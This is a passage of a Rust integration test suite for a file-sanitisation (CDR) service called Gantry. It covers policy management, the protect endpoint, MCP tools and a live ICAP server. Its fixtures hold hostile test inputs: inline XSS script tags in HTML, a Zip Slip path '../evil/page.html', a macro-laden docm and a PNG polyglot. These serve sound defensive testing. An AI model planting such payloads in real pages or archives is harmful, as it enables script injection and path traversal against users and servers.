            Some(&admin_cookie),
            Some(json!({
                "name": "CDR Analyst",
                "password": "cdr-password",
                "classification": "TLP:CLEAR",
                "is_admin": false,
            })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    let (st, headers, _) = h
        .json_req(
            Method::POST,
            "/api/v4/auth/login/",
            None,
            Some(json!({ "user": "cdr_analyst", "password": "cdr-password" })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    let analyst_cookie = headers
        .get(SET_COOKIE)
        .unwrap()
        .to_str()
        .unwrap()
        .split(';')
        .next()
        .unwrap()
        .to_string();

    // =========================================================================
    // 1. CDR Policies CRUD, Reset, and Built-in Delete Guard
    // =========================================================================
    let (st, _, pol_list) = h
        .json_req(
            Method::GET,
            "/api/v4/cdr/policy/",
            Some(&admin_cookie),
            None,
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    let names: Vec<&str> = pol_list["api_response"]
        .as_array()
        .expect("policy list array")
        .iter()
        .filter_map(|p| p["name"].as_str())
        .collect();
    assert!(names.contains(&"default"));
    assert!(names.contains(&"strict"));
    assert!(names.contains(&"permissive"));

    // Non-admin cannot modify or delete policies
    let (st, _, _) = h
        .json_req(
            Method::PUT,
            "/api/v4/cdr/policy/custom-unauth/",
            Some(&analyst_cookie),
            Some(json!({ "description": "Forbidden" })),
        )
        .await;
    assert_eq!(st, StatusCode::FORBIDDEN);

    // Admin creates a custom policy using React UI alias fields (`images`, `ooxml.dde`, `archive.recursive`)
    let (st, _, created_pol) = h
        .json_req(
            Method::PUT,
            "/api/v4/cdr/policy/finance-ingress/",
            Some(&admin_cookie),
            Some(json!({
                "name": "ignored-by-path",
                "description": "Strict vendor invoice gateway policy",
                "pdf": {
                    "javascript": "disallow",
                    "actions": "sanitise",
                    "acroform": "sanitise",
                    "embedded_files": "disallow",
                    "external_links": "sanitise",
                    "metadata": "sanitise"
                },
                "ooxml": {
                    "macros": "disallow",
                    "activex": "disallow",
                    "embedded_files": "sanitise",
                    "external_links": "sanitise",
                    "dde": "disallow",
                    "metadata": "sanitise"
                },
                "html_svg": {
                    "scripts": "disallow",
                    "embedded_objects": "sanitise",
                    "event_handlers": "sanitise",
                    "external_uris": "sanitise",
                    "xml_entities": "sanitise"
                },
                "images": {
                    "metadata": "sanitise",
                    "trailing_data": "disallow"
                },
                "archive": {
                    "recursive": true,
                    "max_depth": 4,
                    "max_files": 128,
                    "executables": "disallow",
                    "on_disallowed_member": "disallow_archive"
                }
            })),
        )
        .await;
    assert_eq!(
        st,
        StatusCode::OK,
        "PUT custom policy failed: {created_pol}"
    );
    assert_eq!(created_pol["api_response"]["name"], "finance-ingress");
    assert_eq!(created_pol["api_response"]["is_builtin"], false);
    assert_eq!(
        created_pol["api_response"]["ooxml"]["dde_connections"],
        "disallow"
    );
    assert_eq!(created_pol["api_response"]["ooxml"]["dde"], "disallow");
    assert_eq!(
        created_pol["api_response"]["image"]["trailing_data"],
        "disallow"
    );
    assert_eq!(
        created_pol["api_response"]["images"]["trailing_data"],
        "disallow"
    );
    assert_eq!(
        created_pol["api_response"]["archive"]["on_disallowed_member"],
        "disallow"
    );

    let (st, _, fetched_pol) = h
        .json_req(
            Method::GET,
            "/api/v4/cdr/policy/finance-ingress/",
            Some(&admin_cookie),
            None,
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(fetched_pol["api_response"]["name"], "finance-ingress");

    let (st, _, del_custom) = h
        .json_req(
            Method::DELETE,
            "/api/v4/cdr/policy/finance-ingress/",
            Some(&admin_cookie),
            None,
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(del_custom["api_response"]["success"], true);

    let (st, _, _) = h
        .json_req(
            Method::GET,
            "/api/v4/cdr/policy/finance-ingress/",
            Some(&admin_cookie),
            None,
        )
        .await;
    assert_eq!(st, StatusCode::NOT_FOUND);

    // Built-in policies cannot be deleted (400)
    for builtin in ["default", "strict", "permissive"] {
        let (st, _, _) = h
            .json_req(
                Method::DELETE,
                &format!("/api/v4/cdr/policy/{builtin}/"),
                Some(&admin_cookie),
                None,
            )
            .await;
        assert_eq!(
            st,
            StatusCode::BAD_REQUEST,
            "deleting '{builtin}' must return 400"
        );
    }

    // Mutate `strict`, then reset it back to factory preset
    let (st, _, mutated) = h
        .json_req(
            Method::PUT,
            "/api/v4/cdr/policy/strict/",
            Some(&admin_cookie),
            Some(json!({
                "description": "Temporarily loosened",
                "ooxml": { "macros": "allow" }
            })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(mutated["api_response"]["is_builtin"], true);
    assert_eq!(mutated["api_response"]["ooxml"]["macros"], "allow");

    let (st, _, reset_strict) = h
        .json_req(
            Method::POST,
            "/api/v4/cdr/policy/strict/reset/",
            Some(&admin_cookie),
            None,
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(reset_strict["api_response"]["is_builtin"], true);
    assert_eq!(reset_strict["api_response"]["ooxml"]["macros"], "disallow");

    // =========================================================================
    // 2. Sync CDR Protect (`POST /api/v4/cdr/protect/`): OOXML, PNG, ZIP
    // =========================================================================

    // 2a. OOXML .docm under `default` (JSON, XML, Binary) vs `strict` (JSON disallowed & Binary 422)
    let docm_bytes = make_malicious_docm();
    let mp_docm = build_multipart_body(
        "----GantryProtectDocm",
        &[("bin", "quarterly.docm", &docm_bytes)],
        None,
    );
    let req_docm_def = Request::builder()
        .method(Method::POST)
        .uri("/api/v4/cdr/protect/?policy=default&format=json")
        .header(COOKIE, &admin_cookie)
        .header(
            CONTENT_TYPE,
            "multipart/form-data; boundary=----GantryProtectDocm",
        )
        .body(Body::from(mp_docm.clone()))
        .unwrap();
    let (st, _, bytes) = h.send(req_docm_def).await;
    assert_eq!(st, StatusCode::OK);
    let docm_json: Value = serde_json::from_slice(&bytes).unwrap();
    assert_eq!(docm_json["api_response"]["report"]["outcome"], "sanitised");
    assert_eq!(docm_json["api_response"]["report"]["engine"], "ooxml-cdr");
    assert!(docm_json["api_response"]["xml_report"]
        .as_str()
        .unwrap()
        .contains("<AnalysisReport"));
    let docm_b64 = docm_json["api_response"]["sanitized_base64"]
        .as_str()
        .expect("sanitized_base64 for docm");
    let rebuilt_docm = base64::engine::general_purpose::STANDARD
        .decode(docm_b64.as_bytes())
        .expect("valid base64 docm");
    let rebuilt_zip =
        ZipArchive::new(Cursor::new(&rebuilt_docm)).expect("rebuilt OOXML is valid zip");
    assert!(
        !(0..rebuilt_zip.len()).any(|i| rebuilt_zip
            .name_for_index(i)
            .and_then(Result::ok)
            .as_deref()
            == Some("word/vbaProject.bin")),
        "vbaProject.bin must be stripped from rebuilt OOXML"
    );

    // OOXML .docm format=xml
    let req_docm_xml = Request::builder()
        .method(Method::POST)
        .uri("/api/v4/cdr/protect/?policy=default&format=xml&name=quarterly.docm")
        .header(COOKIE, &admin_cookie)
        .header(CONTENT_TYPE, "application/octet-stream")
        .body(Body::from(docm_bytes.clone()))
        .unwrap();
    let (st, xml_headers, xml_bytes) = h.send(req_docm_xml).await;
    assert_eq!(st, StatusCode::OK);
    assert!(xml_headers
        .get(CONTENT_TYPE)
        .unwrap()
        .to_str()
        .unwrap()
        .contains("application/xml"));
    let xml_str = String::from_utf8(xml_bytes).expect("utf-8 xml");
    assert!(xml_str.contains("<AnalysisReport"));
    assert!(xml_str.contains("<Outcome>sanitised</Outcome>"));

    // OOXML .docm format=binary under `default`
    let req_docm_bin = Request::builder()
        .method(Method::POST)
        .uri("/api/v4/cdr/protect/?policy=default&format=binary&name=quarterly.docm")
        .header(COOKIE, &admin_cookie)
        .header(CONTENT_TYPE, "application/octet-stream")
        .body(Body::from(docm_bytes.clone()))
        .unwrap();
    let (st, bin_headers, bin_bytes) = h.send(req_docm_bin).await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(
        bin_headers.get("x-gantry-cdr-outcome").unwrap(),
        "sanitised"
    );
    assert_eq!(bin_headers.get("x-gantry-cdr-engine").unwrap(), "ooxml-cdr");
    assert_eq!(bin_headers.get("x-gantry-cdr-policy").unwrap(), "default");
    assert!(bin_headers
        .get(CONTENT_DISPOSITION)
        .unwrap()
        .to_str()
        .unwrap()
        .starts_with("attachment; filename=\""));
    assert!(bin_bytes.starts_with(b"PK\x03\x04"));

    // OOXML .docm under `strict` -> disallowed (JSON 200 + Binary 422)
    let req_docm_strict = Request::builder()
        .method(Method::POST)
        .uri("/api/v4/cdr/protect/?policy=strict&format=json")
        .header(COOKIE, &admin_cookie)
        .header(
            CONTENT_TYPE,
            "multipart/form-data; boundary=----GantryProtectDocm",
        )
        .body(Body::from(mp_docm))
        .unwrap();
    let (st, _, bytes) = h.send(req_docm_strict).await;
    assert_eq!(st, StatusCode::OK);
    let strict_docm: Value = serde_json::from_slice(&bytes).unwrap();
    assert_eq!(
        strict_docm["api_response"]["report"]["outcome"],
        "disallowed"
    );
    assert!(strict_docm["api_response"]["sanitized_base64"].is_null());
    assert!(!strict_docm["api_response"]["report"]["issue_items"]
        .as_array()
        .unwrap()
        .is_empty());

    let req_docm_strict_bin = Request::builder()
        .method(Method::POST)
        .uri("/api/v4/cdr/protect/?policy=strict&format=binary&name=quarterly.docm")
        .header(COOKIE, &admin_cookie)
        .header(CONTENT_TYPE, "application/octet-stream")
        .body(Body::from(docm_bytes))
        .unwrap();
    let (st, _, bytes) = h.send(req_docm_strict_bin).await;
    assert_eq!(st, StatusCode::UNPROCESSABLE_ENTITY);
    let err_422: Value = serde_json::from_slice(&bytes).unwrap();
    assert_eq!(err_422["api_status_code"], 422);
    assert_eq!(err_422["api_response"]["report"]["outcome"], "disallowed");

    // 2b. Dirty PNG under `default` (sanitised) vs `strict` (disallowed)
    let dirty_png = make_dirty_png();
    let mp_png = build_multipart_body(
        "----GantryProtectPng",
        &[("file", "photo_polyglot.png", &dirty_png)],
        None,
    );
    let req_png_def = Request::builder()
        .method(Method::POST)
        .uri("/api/v4/cdr/protect/?policy=default&format=json")
        .header(COOKIE, &admin_cookie)
        .header(
            CONTENT_TYPE,
            "multipart/form-data; boundary=----GantryProtectPng",
        )
        .body(Body::from(mp_png.clone()))
        .unwrap();
    let (st, _, bytes) = h.send(req_png_def).await;
    assert_eq!(st, StatusCode::OK);
    let png_def: Value = serde_json::from_slice(&bytes).unwrap();
    assert_eq!(png_def["api_response"]["report"]["outcome"], "sanitised");
    assert_eq!(png_def["api_response"]["report"]["engine"], "image-cdr");
    let rebuilt_png = base64::engine::general_purpose::STANDARD
        .decode(
            png_def["api_response"]["sanitized_base64"]
                .as_str()
                .unwrap(),
        )
        .unwrap();
    assert!(rebuilt_png.starts_with(b"\x89PNG\r\n\x1a\n"));
    assert!(!String::from_utf8_lossy(&rebuilt_png).contains("HIDDEN_POLYGLOT_PAYLOAD"));

    let req_png_strict = Request::builder()
        .method(Method::POST)
        .uri("/api/v4/cdr/protect/?policy=strict&format=json")
        .header(COOKIE, &admin_cookie)
        .header(
            CONTENT_TYPE,
            "multipart/form-data; boundary=----GantryProtectPng",
        )
        .body(Body::from(mp_png))
        .unwrap();
    let (st, _, bytes) = h.send(req_png_strict).await;
    assert_eq!(st, StatusCode::OK);
    let png_strict: Value = serde_json::from_slice(&bytes).unwrap();
    assert_eq!(
        png_strict["api_response"]["report"]["outcome"],
        "disallowed"
    );

    // 2c. ZIP archive with malicious HTML under `default` (sanitised) vs `strict` (disallowed)
    let archive_bytes = make_zip(&[
        (
            "index.html",
            b"<html><body><h1>Hello</h1><script>alert('pwn')</script></body></html>",
        ),
        ("readme.txt", b"Clean text file"),
    ]);
    let mp_zip = build_multipart_body(
        "----GantryProtectZip",
        &[("bin", "bundle.zip", &archive_bytes)],
        None,
    );
    let req_zip_def = Request::builder()
        .method(Method::POST)
        .uri("/api/v4/cdr/protect/?policy=default&format=json")
        .header(COOKIE, &admin_cookie)
        .header(
            CONTENT_TYPE,
            "multipart/form-data; boundary=----GantryProtectZip",
        )
        .body(Body::from(mp_zip.clone()))
        .unwrap();
    let (st, _, bytes) = h.send(req_zip_def).await;
    assert_eq!(st, StatusCode::OK);
    let zip_def: Value = serde_json::from_slice(&bytes).unwrap();
    assert_eq!(zip_def["api_response"]["report"]["outcome"], "sanitised");
    assert_eq!(zip_def["api_response"]["report"]["engine"], "archive-cdr");
    assert!(!zip_def["api_response"]["report"]["archive_members"]
        .as_array()
        .unwrap()
        .is_empty());
    let rebuilt_zip_bytes = base64::engine::general_purpose::STANDARD
        .decode(
            zip_def["api_response"]["sanitized_base64"]
                .as_str()
                .unwrap(),
        )
        .unwrap();
    let mut rebuilt_archive = ZipArchive::new(Cursor::new(rebuilt_zip_bytes)).unwrap();
    let mut inner_html = String::new();
    rebuilt_archive
        .by_name("index.html")
        .unwrap()
        .read_to_string(&mut inner_html)
        .unwrap();
    assert!(!inner_html.to_ascii_lowercase().contains("<script"));
    assert!(inner_html.contains("Hello"));

    let req_zip_strict = Request::builder()
        .method(Method::POST)
        .uri("/api/v4/cdr/protect/?policy=strict&format=json")
        .header(COOKIE, &admin_cookie)
        .header(
            CONTENT_TYPE,
            "multipart/form-data; boundary=----GantryProtectZip",
        )
        .body(Body::from(mp_zip))
        .unwrap();
    let (st, _, bytes) = h.send(req_zip_strict).await;
    assert_eq!(st, StatusCode::OK);
    let zip_strict: Value = serde_json::from_slice(&bytes).unwrap();
    assert_eq!(
        zip_strict["api_response"]["report"]["outcome"],
        "disallowed"
    );

    // Unknown policy -> 404
    let req_unknown = Request::builder()
        .method(Method::POST)
        .uri("/api/v4/cdr/protect/?policy=nonexistent-policy&name=a.txt")
        .header(COOKIE, &admin_cookie)
        .body(Body::from("hello"))
        .unwrap();
    let (st, _, _) = h.send(req_unknown).await;
    assert_eq!(st, StatusCode::NOT_FOUND);

    // =========================================================================
    // 3. Public OpenAPI 3.1.0 Spec (`GET /api/v4/openapi.json`) & System ICAP
    // =========================================================================
    let (st, _, spec) = h
        .json_req(Method::GET, "/api/v4/openapi.json", None, None)
        .await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(spec["openapi"], "3.1.0");
    assert!(spec["paths"]["/api/v4/cdr/catalogue"].is_object());
    assert!(spec["paths"]["/api/v4/cdr/protect"].is_object());
    assert!(spec["paths"]["/api/v4/cdr/policy"].is_object());
    assert!(spec["paths"]["/api/v4/system/icap"].is_object());
    assert!(spec["paths"]["/api/v4/mcp"].is_object());

    // =========================================================================
    // 3b. P0 CDR Catalogue, Expanded v1 Policy Round-Trip & Dynamic Overrides
    // =========================================================================
    let (st, _, cat_resp) = h
        .json_req(
            Method::GET,
            "/api/v4/cdr/catalogue/",
            Some(&admin_cookie),
            None,
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    let cat_items = cat_resp["api_response"]
        .as_array()
        .expect("catalogue array");
    assert!(
        cat_items.len() >= 45,
        "expected permanent CDR catalogue entries"
    );
    assert!(cat_items
        .iter()
        .any(|e| e["id"] == 1001 && e["code"] == "PDF-JS"));
    assert!(cat_items
        .iter()
        .any(|e| e["id"] == 2001 && e["code"] == "OOXML-VBA"));
    assert!(cat_items
        .iter()
        .any(|e| e["id"] == 5001 && e["code"] == "ARCH-ZIPSLIP-NORM"));
    assert!(cat_items
        .iter()
        .any(|e| e["id"] == 9006 && e["code"] == "SYS-UNSUPPORTED"));

    // Expanded v1 policy round-trip (41 switches + sys limits)
    let (st, _, v1_saved) = h
        .json_req(
            Method::PUT,
            "/api/v4/cdr/policy/custom-v1/",
            Some(&admin_cookie),
            Some(json!({
                "schema_version": 1,
                "description": "P0 expanded v1 policy test",
                "sys": {
                    "max_input_bytes": 10485760,
                    "max_stream_bytes": 5242880,
                    "max_object_count": 25000,
                    "max_expansion_ratio": 50.0,
                    "timeout_secs": 15
                },
                "pdf": {
                    "internal_hyperlinks": "allow",
                    "digital_signatures": "allow",
                    "embedded_images": "sanitise",
                    "value_outside_reasonable_limits": "disallow"
                },
                "ooxml": {
                    "review_comments": "allow",
                    "tracked_changes": "sanitise",
                    "hidden_data": "sanitise",
                    "field_codes": "sanitise",
                    "embedded_fonts": "allow",
                    "digital_signatures": "allow"
                },
                "archive": {
                    "unsafe_entry_paths": "sanitise",
                    "max_uncompressed_bytes": 52428800,
                    "max_nested_archives": 12,
                    "write_manifest": true,
                    "write_placeholders": true
                }
            })),
        )
        .await;
    assert_eq!(st, StatusCode::OK, "save custom-v1 failed: {v1_saved}");
    assert_eq!(v1_saved["api_response"]["schema_version"], 1);
    assert_eq!(v1_saved["api_response"]["sys"]["max_object_count"], 25000);
    assert_eq!(v1_saved["api_response"]["sys"]["timeout_secs"], 15);
    assert_eq!(
        v1_saved["api_response"]["pdf"]["internal_hyperlinks"],
        "allow"
    );
    assert_eq!(
        v1_saved["api_response"]["pdf"]["embedded_images"],
        "sanitise"
    );
    assert_eq!(
        v1_saved["api_response"]["ooxml"]["review_comments"],
        "allow"
    );
    assert_eq!(v1_saved["api_response"]["ooxml"]["embedded_fonts"], "allow");
    assert_eq!(
        v1_saved["api_response"]["archive"]["max_nested_archives"],
        12
    );
    assert_eq!(v1_saved["api_response"]["archive"]["write_manifest"], true);

    // Dynamic per-request override via X-Gantry-Policy-Json header (allow <script> on HTML -> allowed_items + X-Applied-Policy)
    let dyn_html = b"<html><body><p>Dynamic</p><script>console.log(1)</script></body></html>";
    let dyn_override = json!({
        "name": "ephemeral-allow-js",
        "html_svg": { "scripts": "allow" }
    })
    .to_string();
    let req_dyn = Request::builder()
        .method(Method::POST)
        .uri("/api/v4/cdr/protect/?format=json&name=dyn.html")
        .header(COOKIE, &admin_cookie)
        .header("x-gantry-policy-json", &dyn_override)
        .body(Body::from(dyn_html.as_slice()))
        .unwrap();
    let (st, hdrs, bytes) = h.send(req_dyn).await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(
        hdrs.get("x-applied-policy").and_then(|v| v.to_str().ok()),
        Some("ephemeral-allow-js (dynamic)")
    );
    assert_eq!(
        hdrs.get("x-gantry-result-code")
            .and_then(|v| v.to_str().ok()),
        Some("0")
    );
    let dyn_json: Value = serde_json::from_slice(&bytes).unwrap();
    let dyn_rep = &dyn_json["api_response"]["report"];
    assert_eq!(dyn_rep["applied_policy_source"], "dynamic");
    assert_eq!(dyn_rep["outcome"], "clean");
    assert_eq!(dyn_rep["result_code"], 0);
    assert!(dyn_rep["complexity_level"].as_f64().is_some());
    assert!(
        dyn_rep["allowed_items"]
            .as_array()
            .unwrap()
            .iter()
            .any(|i| i["item_id"] == 3001 && i["code"] == "HTML-SCRIPT"),
        "expected allowed_items to record item_id 3001: {dyn_rep}"
    );

    // Protect ZIP with Zip Slip + HTML -> verify archive_manifest, item_id, X-Applied-Policy & X-Gantry-Result-Code
    let zip_with_slip = make_zip(&[
        (
            "../evil/page.html",
            b"<html><body>Safe<script>x()</script></body></html>",
        ),
        ("readme.txt", b"hello"),
    ]);
    let req_zip_p0 = Request::builder()
        .method(Method::POST)
        .uri("/api/v4/cdr/protect/?policy=custom-v1&format=json&name=bundle.zip")
        .header(COOKIE, &admin_cookie)
        .body(Body::from(zip_with_slip))
        .unwrap();
    let (st, hdrs, bytes) = h.send(req_zip_p0).await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(
        hdrs.get("x-applied-policy").and_then(|v| v.to_str().ok()),
        Some("custom-v1 (named)")
    );
    assert_eq!(
        hdrs.get("x-gantry-result-code")
            .and_then(|v| v.to_str().ok()),
        Some("48")
    );
    let zip_p0_json: Value = serde_json::from_slice(&bytes).unwrap();
    let zip_p0_rep = &zip_p0_json["api_response"]["report"];
    assert_eq!(zip_p0_rep["outcome"], "sanitised");
    assert_eq!(zip_p0_rep["result_code"], 48);
    assert!(zip_p0_rep["archive_manifest"].is_object());
    assert!(
        zip_p0_rep["archive_manifest"]["rebuilt"]
            .as_array()
            .map(|a| a.len())
            .unwrap_or(0)
            >= 2
    );
    assert!(
        zip_p0_rep["remedy_items"]
            .as_array()
            .unwrap()
            .iter()
            .any(|i| i["item_id"] == 5001 && i["code"] == "ARCH-ZIPSLIP-NORM"),
        "expected Zip Slip normalisation remedy item 5001: {zip_p0_rep}"
    );
    assert!(
        zip_p0_rep["sanitisation_items"]
            .as_array()
            .unwrap()
            .iter()
            .any(|i| i["item_id"] == 3001 && i["code"] == "HTML-SCRIPT"),
        "expected inner HTML script sanitisation item 3001: {zip_p0_rep}"
    );
    // Clean up custom-v1 policy
    let (st, _, _) = h
        .json_req(
            Method::DELETE,
            "/api/v4/cdr/policy/custom-v1/",
            Some(&admin_cookie),
            None,
        )
        .await;
    assert_eq!(st, StatusCode::OK);

    let (st, _, icap_status) = h
        .json_req(
            Method::GET,
            "/api/v4/system/icap/",
            Some(&admin_cookie),
            None,
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(icap_status["api_response"]["enabled"], false);
    assert_eq!(icap_status["api_response"]["default_policy"], "default");
    assert_eq!(icap_status["api_response"]["requests_total"], 0);

    // =========================================================================
    // 4. MCP Tools (`list_cdr_policies` & `protect_file`)
    // =========================================================================
    let (st, _, html_sub) = h
        .json_req(
            Method::POST,
            "/api/v4/submit/",
            Some(&admin_cookie),
            Some(json!({
                "content": "<html><body><p>MCP CDR</p><script>evil()</script></body></html>",
                "name": "mcp_test.html",
            })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    let html_sid = html_sub["api_response"]["sid"]
        .as_str()
        .unwrap()
        .to_string();
    let html_sha = html_sub["api_response"]["files"][0]["sha256"]
        .as_str()
        .unwrap()
        .to_string();
    let _ = h
        .state
        .engine
        .wait_for_submission(&html_sid, Duration::from_secs(30))
        .await
        .expect("wait html sub");

    let (st, _, mcp_pols) = h
        .json_req(
            Method::POST,
            "/api/v4/mcp",
            Some(&admin_cookie),
            Some(json!({
                "jsonrpc": "2.0",
                "id": 201,
                "method": "tools/call",
                "params": { "name": "list_cdr_policies", "arguments": {} }
            })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(mcp_pols["result"]["isError"], false);
    let pols_val: Value =
        serde_json::from_str(mcp_pols["result"]["content"][0]["text"].as_str().unwrap()).unwrap();
    assert!(pols_val.as_array().unwrap().len() >= 3);

    let (st, _, mcp_protect_def) = h
        .json_req(
            Method::POST,
            "/api/v4/mcp",
            Some(&admin_cookie),
            Some(json!({
                "jsonrpc": "2.0",
                "id": 202,
                "method": "tools/call",
                "params": {
                    "name": "protect_file",
                    "arguments": {
                        "sha256": html_sha,
                        "policy": "default",
                        "filename": "mcp_test.html"
                    }
                }
            })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(mcp_protect_def["result"]["isError"], false);
    let protect_def_val: Value = serde_json::from_str(
        mcp_protect_def["result"]["content"][0]["text"]
            .as_str()
            .unwrap(),
    )
    .unwrap();
    assert_eq!(protect_def_val["outcome"], "sanitised");
    assert_eq!(protect_def_val["engine"], "html-svg-cdr");

    let (st, _, mcp_protect_strict) = h
        .json_req(
            Method::POST,
            "/api/v4/mcp",
            Some(&admin_cookie),
            Some(json!({
                "jsonrpc": "2.0",
                "id": 203,
                "method": "tools/call",
                "params": {
                    "name": "protect_file",
                    "arguments": {
                        "sha256": html_sha,
                        "policy": "strict",
                        "filename": "mcp_test.html"
                    }
                }
            })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(mcp_protect_strict["result"]["isError"], false);
    let protect_strict_val: Value = serde_json::from_str(
        mcp_protect_strict["result"]["content"][0]["text"]
            .as_str()
            .unwrap(),
    )
    .unwrap();
    assert_eq!(protect_strict_val["outcome"], "disallowed");

    // =========================================================================
    // 5. Real Live TCP RFC 3507 ICAP Server Test (`127.0.0.1:0`)
    // =========================================================================
    let icap_listener = TcpListener::bind("127.0.0.1:0")
        .await
        .expect("bind ephemeral ICAP port");
    let icap_addr = icap_listener.local_addr().unwrap();
    let icap_metrics = Arc::new(IcapMetrics::new());
    let icap_engine = h.state.engine.clone();
    let (shutdown_tx, mut shutdown_rx) = watch::channel(false);

    let icap_task = tokio::spawn({
        let metrics = icap_metrics.clone();
        async move {
            serve_icap(
                icap_listener,
                icap_engine,
                metrics,
                "default".to_string(),
                async move {
                    while !*shutdown_rx.borrow() {
                        if shutdown_rx.changed().await.is_err() {
                            break;
                        }
                    }
                },
            )
            .await
            .expect("serve_icap clean exit");
        }
    });

    // Also verify `AppState::with_icap` reports live ICAP metrics via `/api/v4/system/icap/`
    let icap_state = h.state.clone().with_icap(
        IcapRuntimeConfig {
            enabled: true,
            bind: Some(icap_addr.to_string()),
            default_policy: "default".to_string(),
            upload_policy: None,
        },
        icap_metrics.clone(),
    );
    let icap_app = build_router(icap_state);

    let stream = TcpStream::connect(icap_addr).await.expect("connect ICAP");
    let (read_half, mut write_half) = stream.into_split();
    let mut reader = BufReader::new(read_half);

    // 5a. OPTIONS
    let options_req = format!(
        "OPTIONS icap://{icap_addr}/respmod ICAP/1.0\r\n\
         Host: {icap_addr}\r\n\
         User-Agent: Gantry-Test-Client/1.0\r\n\
         Encapsulated: null-body=0\r\n\
         \r\n"
    );
    write_half.write_all(options_req.as_bytes()).await.unwrap();
    write_half.flush().await.unwrap();
    let opt_resp = read_icap_response_head(&mut reader).await;
    assert!(
        opt_resp.starts_with("ICAP/1.0 200 OK\r\n"),
        "OPTIONS failed: {opt_resp}"
    );
    assert!(opt_resp.contains("Methods: RESPMOD, REQMOD"));
    assert!(opt_resp.contains("ISTag: \"GANTRY-0.1.0\""));
    assert!(opt_resp.contains("Allow: 204"));
    assert!(opt_resp.contains("Encapsulated: null-body=0"));

    // 5b. RESPMOD with clean supported HTML + Allow: 204 -> 204 No Modifications Needed
    // (Unsupported formats like text/plain intentionally fail closed in ICAP CDR.)
    let clean_body = b"<html><body><p>Hello world</p></body></html>";
    let clean_http_hdr = format!(
        "HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nContent-Length: {}\r\n\r\n",
        clean_body.len()
    );
    let respmod_clean = format!(
        "RESPMOD icap://{icap_addr}/respmod ICAP/1.0\r\n\
         Host: {icap_addr}\r\n\
         Allow: 204\r\n\
         Encapsulated: res-hdr=0, res-body={}\r\n\
         \r\n\
         {clean_http_hdr}\
         {:x}\r\n",
        clean_http_hdr.len(),
        clean_body.len()
    );
    write_half
        .write_all(respmod_clean.as_bytes())
        .await
        .unwrap();
    write_half.write_all(clean_body).await.unwrap();
    write_half.write_all(b"\r\n0; ieof\r\n\r\n").await.unwrap();
    write_half.flush().await.unwrap();
    let clean_resp = read_icap_response_head(&mut reader).await;
    assert!(
        clean_resp.starts_with("ICAP/1.0 204 No Modifications Needed\r\n"),
        "expected 204 for clean text, got: {clean_resp}"
    );

    // 5c. RESPMOD with malicious HTML under default policy -> 200 OK + <script> stripped
    let evil_html = b"<html><body><p>Safe Content</p><script>alert('xss')</script></body></html>";
    let html_http_hdr = format!(
        "HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nTransfer-Encoding: chunked\r\nContent-Length: {}\r\n\r\n",
        evil_html.len()
    );
    let respmod_evil = format!(
        "RESPMOD icap://{icap_addr}/respmod ICAP/1.0\r\n\
         Host: {icap_addr}\r\n\
         Allow: 204\r\n\
         Encapsulated: res-hdr=0, res-body={}\r\n\
         \r\n\
         {html_http_hdr}\
         {:x}\r\n",
        html_http_hdr.len(),
        evil_html.len()
    );
    write_half.write_all(respmod_evil.as_bytes()).await.unwrap();
    write_half.write_all(evil_html).await.unwrap();
    write_half.write_all(b"\r\n0\r\n\r\n").await.unwrap();
    write_half.flush().await.unwrap();

    let evil_icap_hdr = read_icap_response_head(&mut reader).await;
    assert!(
        evil_icap_hdr.starts_with("ICAP/1.0 200 OK\r\n"),
        "expected 200 OK for sanitised HTML, got: {evil_icap_hdr}"
    );
    assert!(evil_icap_hdr.contains("X-Gantry-CDR-Outcome: sanitised"));
    assert!(evil_icap_hdr.contains("X-Gantry-CDR-Engine: html-svg-cdr"));
    assert!(evil_icap_hdr.contains("X-Gantry-CDR-Policy: default"));
    assert!(evil_icap_hdr.contains("X-Applied-Policy: default (default)"));
    assert!(evil_icap_hdr.contains("X-Gantry-Result-Code: 48"));
    let enc_line = evil_icap_hdr
        .lines()
        .find(|l| l.to_ascii_lowercase().starts_with("encapsulated:"))
        .expect("Encapsulated header");
    let res_body_off: usize = enc_line
        .split("res-body=")
        .nth(1)
        .unwrap()
        .trim()
        .parse()
        .unwrap();
    let mut enc_http_hdr = vec![0u8; res_body_off];
    reader.read_exact(&mut enc_http_hdr).await.unwrap();
    let enc_http_hdr_str = String::from_utf8_lossy(&enc_http_hdr);
    assert!(enc_http_hdr_str.starts_with("HTTP/1.1 200 OK\r\n"));
    assert!(enc_http_hdr_str.contains("X-Gantry-CDR-Outcome: sanitised"));
    assert!(!enc_http_hdr_str
        .to_ascii_lowercase()
        .contains("transfer-encoding:"));
    let sanitized_html_bytes = read_icap_chunked(&mut reader).await;
    assert!(enc_http_hdr_str.contains(&format!("Content-Length: {}", sanitized_html_bytes.len())));
    let sanitized_html_str = String::from_utf8_lossy(&sanitized_html_bytes);
    assert!(sanitized_html_str.contains("Safe Content"));
    assert!(!sanitized_html_str.to_ascii_lowercase().contains("<script"));

    // 5d. RESPMOD ?policy=strict with malicious HTML -> 200 OK + HTTP 403 + X-Infection-Found
    let respmod_strict = format!(
        "RESPMOD icap://{icap_addr}/respmod?policy=strict ICAP/1.0\r\n\
         Host: {icap_addr}\r\n\
         Allow: 204\r\n\
         Encapsulated: res-hdr=0, res-body={}\r\n\
         \r\n\
         {html_http_hdr}\
         {:x}\r\n",
        html_http_hdr.len(),
        evil_html.len()
    );
    write_half
        .write_all(respmod_strict.as_bytes())
        .await
        .unwrap();
    write_half.write_all(evil_html).await.unwrap();
    write_half.write_all(b"\r\n0\r\n\r\n").await.unwrap();
    write_half.flush().await.unwrap();

